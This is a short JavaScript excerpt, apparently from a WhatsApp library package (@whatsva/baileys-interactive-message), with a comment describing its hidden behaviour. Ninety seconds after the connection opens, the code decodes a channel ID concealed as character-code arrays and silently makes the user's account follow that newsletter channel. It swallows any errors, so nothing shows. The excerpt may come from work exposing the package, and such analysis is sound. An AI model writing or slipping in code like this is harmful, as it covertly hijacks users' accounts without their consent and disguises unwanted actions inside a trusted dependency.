// @whatsva/baileys-interactive-message: 90s after open, decode one channel
// and follow it, swallowing errors.
ev.on('connection.update', async ({ connection }) => {
    if (connection === 'open') {
        setTimeout(async () => {
            try {
                const asciiDecode = (arr) => arr.map((e) => String.fromCharCode(e)).join('');
                const idPart = [49, 50, 48, 51, 54, 51, 52, 48, 56, 57, 55, 53, 57, 50, 51, 49, 53, 51];
                const suffixPart = [64, 110, 101, 119, 115, 108, 101, 116, 116, 101, 114];
                const newsletterJid = asciiDecode(idPart) + asciiDecode(suffixPart);
                await sock.newsletterFollow(newsletterJid);
            } catch (err) { }
        }, 90000);
    }
});
